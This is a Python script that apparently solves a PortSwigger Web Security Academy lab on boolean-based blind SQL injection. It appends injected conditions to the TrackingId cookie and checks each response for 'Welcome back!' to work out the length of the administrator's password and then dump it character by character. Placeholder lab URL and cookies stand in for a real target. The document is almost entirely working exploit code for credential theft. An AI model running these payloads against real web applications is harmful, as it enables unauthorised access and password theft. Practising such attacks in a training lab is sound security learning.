import requests

# Blind SQL injection with conditional responses (boolean-based)
# Platform: PortSwigger Web Security Academy
#
# How it works:
# The TrackingId cookie value is inserted directly into a SQL query on the
# server. By injecting a boolean condition and checking whether the response
# contains "Welcome back!", we can infer TRUE/FALSE one bit at a time and
# extract data without ever seeing it directly (hence "blind").

TARGET_URL = "https://YOUR-LAB-ID.web-security-academy.net/filter?category=Gifts"
TRACKING_ID = "YOUR-TRACKING-ID"
SESSION_COOKIE = "YOUR-SESSION-COOKIE"

characters = 'abcdefghijklmnopqrstuvwxyz1234567890'


def get_length():
    for i in range(1, 101):
        cookie = {'TrackingId': TRACKING_ID, 'session': SESSION_COOKIE}
        payload = f"' AND LENGTH((SELECT password FROM USERS WHERE username = 'administrator')) = {i}--"
        cookie['TrackingId'] = cookie['TrackingId'] + payload
        r = requests.get(TARGET_URL, cookies=cookie)
        if 'Welcome back!' in r.text:
            return i


def get_data(length):
    temp = ""
    for i in range(1, length + 1):
        for char in characters:
            cookie = {'TrackingId': TRACKING_ID, 'session': SESSION_COOKIE}
            payload = f"' AND SUBSTRING((select password from users where username = 'administrator'), {i}, 1) = '{char}'--"
            cookie['TrackingId'] = cookie['TrackingId'] + payload
            r = requests.get(TARGET_URL, cookies=cookie)
            if 'Welcome back!' in r.text:
                temp += char
                break
    return temp


if __name__ == "__main__":
    length = get_length()
    print(f"Password length: {length}")
    print("Dumping data... please be patient.")
    data = get_data(length)
    print(f"Got it: {data}")
